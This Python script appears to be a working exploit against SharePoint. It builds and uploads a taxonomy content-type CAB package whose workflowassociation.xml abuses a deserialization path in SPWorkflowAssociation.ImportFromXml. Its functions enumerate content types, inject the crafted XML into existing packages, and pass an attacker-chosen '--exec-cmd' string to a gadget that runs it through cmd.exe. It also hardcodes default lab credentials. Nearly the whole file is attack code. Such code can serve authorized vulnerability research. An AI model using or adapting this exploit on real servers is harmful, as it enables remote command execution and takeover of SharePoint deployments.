#!/usr/bin/env python3
r"""
Build and optionally upload a SharePoint Taxonomy Content Type Sync package that carries
workflowassociation.xml into the SPWorkflowAssociation.ImportFromXml -> SPAutoSerializingObject path.

Default target: http://sp01 with sp_user1:Windows1.
Modes:
  probe  - query default keyword/site-collection term stores through CSOM
  build  - only build CAB package
  upload - build and call TermStore.UploadPackages over CSOM multipart/related
"""
import argparse, pathlib, shutil, subprocess, uuid, re, sys, json
from xml.sax.saxutils import escape
import requests
from requests_ntlm import HttpNtlmAuth

ILIST_TYPE = 'System.Collections.Specialized.StringCollection, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089'
SPWA_TYPE = 'Microsoft.SharePoint.Workflow.SPWorkflowAssociation, Microsoft.SharePoint, Version=16.0.0.0, Culture=neutral, PublicKeyToken=71e9bce111e9429c'
TAX_SESSION_TYPEID = '{981cbc68-9edc-4f8d-872f-71146fcbb84f}'
EXEC_GADGET_TYPE = 'Codex.SharePoint.DeserializeGadget.ExecStringList, Codex.SharePoint.DeserializeGadget, Version=0.0.0.0, Culture=neutral, PublicKeyToken=aea88760e6e8cc7a'


def ntlm_session(user, password):
    s = requests.Session()
    s.auth = HttpNtlmAuth(user, password)
    s.headers.update({'User-Agent': 'codex-sp-taxpkg/1.0'})
    return s


def context_digest(s, base, site):
    url = base.rstrip('/') + site.rstrip('/') + '/_api/contextinfo'
    r = s.post(url, headers={'Accept': 'application/json;odata=nometadata'}, timeout=30)
    r.raise_for_status()
    return r.json()['FormDigestValue']


def enumerate_ctids(s, base, site):
    url = base.rstrip('/') + site.rstrip('/') + "/_api/web/ContentTypes?$select=Name,StringId,Group,Hidden&$top=200"
    r = s.get(url, headers={'Accept': 'application/json;odata=nometadata'}, timeout=30)
    r.raise_for_status()
    data = r.json()
    items = data.get('value', data.get('d', {}).get('results', []))
    cts = []
    for it in items:
        sid = it.get('StringId') or it.get('StringID') or it.get('Id')
        name = it.get('Name')
        if sid:
            cts.append({'name': name, 'ctid': sid, 'group': it.get('Group'), 'hidden': it.get('Hidden')})
    return cts


def choose_ctid(cts):
    preferred_names = (
        'Document', 'Item', 'Page', 'Workflow', 'Task',
        'Custom', 'Content Type', 'Web Page', 'Wiki Page'
    )
    for needle in preferred_names:
        for ct in cts:
            if ct['name'] and needle.lower() in ct['name'].lower():
                return ct
    for ct in cts:
        if ct['ctid'].startswith('0x'):
            return ct
    return cts[0] if cts else None


def csom_request(s, base, site, digest, xml_bytes, binary=None, timeout=180):
    url = base.rstrip('/') + site.rstrip('/') + '/_vti_bin/client.svc/ProcessQuery'
    if binary is None:
        r = s.post(url, data=xml_bytes, headers={'Content-Type': 'text/xml', 'X-RequestDigest': digest}, timeout=90)
        return r
    boundary = 'D1995E12-4610-4C2B-AB08-C1A0ECE8CE4D+id=1'
    start = '<http://sharepoint.microsoft.com/client/start>'
    parts = []
    def add(headers, data):
        head = f'--{boundary}\r\n' + ''.join(f'{k}: {v}\r\n' for k, v in headers.items()) + '\r\n'
        parts.append(head.encode() + data + b'\r\n')
    add({
        'Content-ID': start,
        'Content-Transfer-Encoding': '8bit',
        'Content-Type': 'application/xop+xml;charset=utf-8;type="application/xml"',
        'Content-Length': str(len(xml_bytes)),
    }, xml_bytes)
    add({
        'Content-ID': '<http://sharepoint.microsoft.com/4>',
        'Content-Transfer-Encoding': 'binary',
        'Content-Type': 'application/octet-stream',
        'Content-Length': str(len(binary)),
    }, binary)
    body = b''.join(parts) + f'--{boundary}--\r\n'.encode()
    headers = {
        'X-RequestDigest': digest,
        'Content-Type': f'multipart/related; type="application/xop+xml"; boundary="{boundary}"; start="{start}"',
    }
    return s.post(url, data=body, headers=headers, timeout=timeout)


def csom_termstore_xml(method):
    attrs = 'AddExpandoFieldTypeSuffix="true" SchemaVersion="15.0.0.0" LibraryVersion="16.0.0.0" ApplicationName="Python" xmlns="http://schemas.microsoft.com/sharepoint/clientquery/2009"'
    return f'''<Request {attrs}><Actions>
<ObjectPath Id="1" ObjectPathId="1" />
<ObjectPath Id="2" ObjectPathId="2" />
<Query Id="3" ObjectPathId="2"><Query SelectAllProperties="true"><Properties /></Query></Query>
</Actions><ObjectPaths>
<StaticMethod Id="1" TypeId="{TAX_SESSION_TYPEID}" Name="GetTaxonomySession" />
<Method Id="2" ParentId="1" Name="{method}" />
</ObjectPaths></Request>'''.encode()


def summarize_termstore_response(text):
    is_null = '"IsNull":true' in text or '"IsNull": true' in text
    ids = re.findall(r'"Id":"([0-9a-fA-F-]{36})"', text)
    name = re.search(r'"Name":"([^"]+)"', text)
    return {'is_null': is_null, 'ids': ids, 'name': name.group(1) if name else None}


def make_ctid(parent='0x0101'):
    return parent + '00' + uuid.uuid4().hex.upper()


def build_package(outdir, web_id, ctid=None, name=None):
    ctid = ctid or make_ctid()
    name = name or ('CodexTaxCT_' + uuid.uuid4().hex[:8])
    job = 'taxpkg_' + uuid.uuid4().hex[:8]
    work = pathlib.Path(outdir) / job
    if work.exists():
        shutil.rmtree(work)
    work.mkdir(parents=True)
    manifest = f'''<?xml version="1.0" encoding="utf-8"?>
<SPObjects xmlns="urn:deployment-manifest-schema">
  <SPObject Id="{uuid.uuid4()}" ObjectType="SPContentType" ParentId="{web_id}" ParentWebId="{web_id}" ParentWebUrl="/" Url="/">
    <ContentType ID="{ctid}" ParentWebId="{web_id}" Name="{name}" Group="Codex" Description="Taxonomy package repro" NewDocumentControl="" RequireClientRenderingOnNew="FALSE" Scope="/" Version="0" NextChildByte="0" ReadOnly="FALSE">
      <Folder TargetName="_cts/{name}" />
      <FieldRefs>
        <FieldRef ID="{{c042a256-787d-4a6f-8a8a-cf6ab767f12d}}" Name="ContentType" />
        <FieldRef ID="{{fa564e0f-0c70-4ab9-b863-0177e6ddd247}}" Name="Title" />
      </FieldRefs>
      <XmlDocuments />
    </ContentType>
  </SPObject>
</SPObjects>
'''
    systemdata = '''<?xml version="1.0" encoding="utf-8"?>
<SystemData xmlns="urn:deployment-systemdata-schema">
  <SchemaVersion Version="15.0.0.0" Build="16.0.10337.12109" DatabaseVersion="12910" SiteVersion="15" ObjectsProcessed="1" />
  <ManifestFiles><ManifestFile Name="manifest1.xml" /></ManifestFiles>
  <SystemObjects />
</SystemData>
'''
    workflow = f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWA_TYPE}">
      <fld name="m_updatedProp" type="{ILIST_TYPE}">
        <sFld type="String">x</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
'''
    (work / 'manifest1.xml').write_text(manifest, encoding='utf-8')
    (work / 'SystemData.xml').write_text(systemdata, encoding='utf-8')
    (work / 'workflowassociation.xml').write_text(workflow, encoding='utf-8')
    cab = pathlib.Path(outdir) / (job + '.cab')
    if cab.exists():
        cab.unlink()
    subprocess.check_call(['gcab', '-c', str(cab), 'SystemData.xml', 'manifest1.xml', 'workflowassociation.xml'], cwd=str(work))
    return work, cab, ctid, name


def xml_attr(s):
    return escape(s, {'"': '&quot;'})


def xml_text(s):
    return escape(s)


def workflowassociation_xml(gadget_type=None, child_value=None):
    gadget_type = gadget_type or ILIST_TYPE
    child_value = 'x' if child_value is None else child_value
    return f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{xml_attr(SPWA_TYPE)}">
      <fld name="m_updatedProp" type="{xml_attr(gadget_type)}">
        <sFld type="String">{xml_text(child_value)}</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
'''


def inject_workflow_into_cab(cab_path, outdir, ctid=None, name=None, gadget_type=None, child_value=None):
    src = pathlib.Path(cab_path)
    if not src.exists():
        raise SystemExit(f'CAB not found: {src}')
    job = 'taxpkg_inject_' + uuid.uuid4().hex[:8]
    work = pathlib.Path(outdir) / job
    if work.exists():
        shutil.rmtree(work)
    work.mkdir(parents=True)
    subprocess.check_call(['cabextract', '-q', '-d', str(work), str(src)])
    manifest = (work / 'manifest1.xml').read_text(encoding='utf-8-sig', errors='replace')
    if not ctid:
        m = re.search(r'<ContentType\b[^>]*\bID="([^"]+)"', manifest)
        if not m:
            raise SystemExit('could not infer content type ID from manifest1.xml; pass --ctid')
        ctid = m.group(1)
    if not name:
        m = re.search(r'<ContentType\b[^>]*\bName="([^"]+)"', manifest)
        name = m.group(1) if m else src.stem
    (work / 'workflowassociation.xml').write_text(workflowassociation_xml(gadget_type, child_value), encoding='utf-8')
    out_cab = pathlib.Path(outdir) / (job + '.cab')
    preferred = [
        'ExportSettings.xml', 'Manifest.xml', 'manifest1.xml', 'Requirements.xml',
        'RootObjectMap.xml', 'SystemData.xml', 'UserGroup.xml', 'workflowassociation.xml'
    ]
    files = [f for f in preferred if (work / f).exists()]
    files += sorted(p.name for p in work.iterdir() if p.is_file() and p.name not in files)
    subprocess.check_call(['gcab', '-c', str(out_cab), *files], cwd=str(work))
    return work, out_cab, ctid, name


def build_attack_cab(outdir, web_id, ctid=None, name=None, gadget_type=None, child_value=None):
    ctid = ctid or make_ctid()
    name = name or ('CodexTaxCT_' + uuid.uuid4().hex[:8])
    job = 'taxpkg_attack_' + uuid.uuid4().hex[:8]
    work = pathlib.Path(outdir) / job
    if work.exists():
        shutil.rmtree(work)
    work.mkdir(parents=True)
    manifest = f'''<?xml version="1.0" encoding="utf-8"?>
<SPObjects xmlns="urn:deployment-manifest-schema">
  <SPObject Id="{uuid.uuid4()}" ObjectType="SPContentType" ParentId="{web_id}" ParentWebId="{web_id}" ParentWebUrl="/" Url="/">
    <ContentType ID="{ctid}" ParentWebId="{web_id}" Name="{name}" Group="Codex" Description="Taxonomy attack package" NewDocumentControl="" RequireClientRenderingOnNew="FALSE" Scope="/" Version="0" NextChildByte="0" ReadOnly="FALSE">
      <Folder TargetName="_cts/{name}" />
      <FieldRefs>
        <FieldRef ID="{{c042a256-787d-4a6f-8a8a-cf6ab767f12d}}" Name="ContentType" />
        <FieldRef ID="{{fa564e0f-0c70-4ab9-b863-0177e6ddd247}}" Name="Title" />
      </FieldRefs>
      <XmlDocuments />
    </ContentType>
  </SPObject>
</SPObjects>
'''
    systemdata = '''<?xml version="1.0" encoding="utf-8"?>
<SystemData xmlns="urn:deployment-systemdata-schema">
  <SchemaVersion Version="15.0.0.0" Build="16.0.10337.12109" DatabaseVersion="12910" SiteVersion="15" ObjectsProcessed="1" />
  <ManifestFiles><ManifestFile Name="manifest1.xml" /></ManifestFiles>
  <SystemObjects />
</SystemData>
'''
    (work / 'manifest1.xml').write_text(manifest, encoding='utf-8')
    (work / 'SystemData.xml').write_text(systemdata, encoding='utf-8')
    (work / 'workflowassociation.xml').write_text(workflowassociation_xml(gadget_type, child_value), encoding='utf-8')
    cab = pathlib.Path(outdir) / (job + '.cab')
    if cab.exists():
        cab.unlink()
    subprocess.check_call(['gcab', '-c', str(cab), 'SystemData.xml', 'manifest1.xml', 'workflowassociation.xml'], cwd=str(work))
    return work, cab, ctid, name


def upload_package(args):
    s = ntlm_session(args.user, args.password)
    digest = context_digest(s, args.base, args.site)
    auto_ctid = None
    if not args.ctid:
        cts = enumerate_ctids(s, args.base, args.site)
        auto_ctid = choose_ctid(cts)
        if auto_ctid:
            print(f"[+] auto-ctid name={auto_ctid['name']} ctid={auto_ctid['ctid']} group={auto_ctid.get('group')} hidden={auto_ctid.get('hidden')}")
        else:
            raise SystemExit('failed to enumerate any content types; pass --ctid manually')
    if args.cab:
        if args.inject_workflow:
            child_value = args.exec_cmd if args.exec_cmd else None
            gadget_type = args.gadget_type or (EXEC_GADGET_TYPE if args.exec_cmd else None)
            work, cab, ctid, name = inject_workflow_into_cab(args.cab, args.outdir, args.ctid or auto_ctid['ctid'], args.name, gadget_type, child_value)
        else:
            cab = pathlib.Path(args.cab)
            if not args.ctid and not auto_ctid:
                raise SystemExit('--ctid is required with --cab unless auto-enumeration succeeds')
            work = cab.parent
            ctid = args.ctid or auto_ctid['ctid']
            name = args.name or cab.stem
    else:
        if args.exec_cmd:
            work, cab, ctid, name = build_attack_cab(
                args.outdir,
                args.web_id,
                args.ctid or (auto_ctid['ctid'] if auto_ctid else None),
                args.name or (auto_ctid['name'] if auto_ctid else None),
                args.gadget_type or EXEC_GADGET_TYPE,
                args.exec_cmd,
            )
        else:
            work, cab, ctid, name = build_package(args.outdir, args.web_id, args.ctid or (auto_ctid['ctid'] if auto_ctid else None), args.name or (auto_ctid['name'] if auto_ctid else None))
    binary = cab.read_bytes()
    attrs = 'AddExpandoFieldTypeSuffix="true" SchemaVersion="15.0.0.0" LibraryVersion="16.0.0.0" ApplicationName="Python" xmlns="http://schemas.microsoft.com/sharepoint/clientquery/2009"'
    xml = f'''<Request {attrs}><Actions>
<ObjectPath Id="1" ObjectPathId="1" />
<ObjectPath Id="2" ObjectPathId="2" />
<Method Name="UploadPackages" Id="3" ObjectPathId="2"><Parameters>
<Parameter Type="String">{ctid}</Parameter>
<Parameter Type="Binary"><Include href="cid:http://sharepoint.microsoft.com/4" /></Parameter>
<Parameter Type="String"></Parameter>
<Parameter Type="Int32">0</Parameter>
</Parameters></Method>
</Actions><ObjectPaths>
<StaticMethod Id="1" TypeId="{TAX_SESSION_TYPEID}" Name="GetTaxonomySession" />
<Method Id="2" ParentId="1" Name="GetDefaultKeywordsTermStore" />
</ObjectPaths></Request>'''.encode()
    r = csom_request(s, args.base, args.site, digest, xml, binary=binary, timeout=args.timeout)
    print(f'[+] package_dir={work}')
    print(f'[+] cab={cab} size={cab.stat().st_size} ctid={ctid} name={name}')
    print(f'[+] upload HTTP {r.status_code} {r.headers.get("Content-Type")}')
    print(r.text[:args.print_bytes])


def probe(args):
    s = ntlm_session(args.user, args.password)
    digest = context_digest(s, args.base, args.site)
    for meth in ('GetDefaultKeywordsTermStore', 'GetDefaultSiteCollectionTermStore'):
        r = csom_request(s, args.base, args.site, digest, csom_termstore_xml(meth))
        print(f'[{meth}] HTTP {r.status_code} {summarize_termstore_response(r.text)}')
        print(r.text[:args.print_bytes])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('mode', choices=['probe', 'build', 'upload'])
    ap.add_argument('--base', default='http://sp01')
    ap.add_argument('--site', default='')
    ap.add_argument('--user', default='sp_user1')
    ap.add_argument('--password', default='Windows1')
    ap.add_argument('--web-id', default='a76acc23-48a7-4f89-9ecc-f5855a8d059a')
    ap.add_argument('--ctid')
    ap.add_argument('--name')
    ap.add_argument('--outdir', default='/tmp')
    ap.add_argument('--cab', help='existing CAB/CMP package to upload instead of building the minimal package')
    ap.add_argument('--inject-workflow', action='store_true', help='extract --cab, inject malicious workflowassociation.xml, repack, then upload')
    ap.add_argument('--gadget-type', help='assembly-qualified IList/ICollection gadget type used with --exec-cmd/--inject-workflow')
    ap.add_argument('--exec-cmd', help='command string placed as the first String child of --gadget-type; default gadget runs it via cmd.exe /c')
    ap.add_argument('--timeout', type=int, default=180)
    ap.add_argument('--print-bytes', type=int, default=4000)
    args = ap.parse_args()
    if args.inject_workflow and not args.cab:
        args.cab = None
    if args.mode == 'probe':
        probe(args)
    elif args.mode == 'build':
        work, cab, ctid, name = build_package(args.outdir, args.web_id, args.ctid, args.name)
        print(f'[+] package_dir={work}\n[+] cab={cab}\n[+] ctid={ctid}\n[+] name={name}')
    else:
        upload_package(args)

if __name__ == '__main__':
    main()
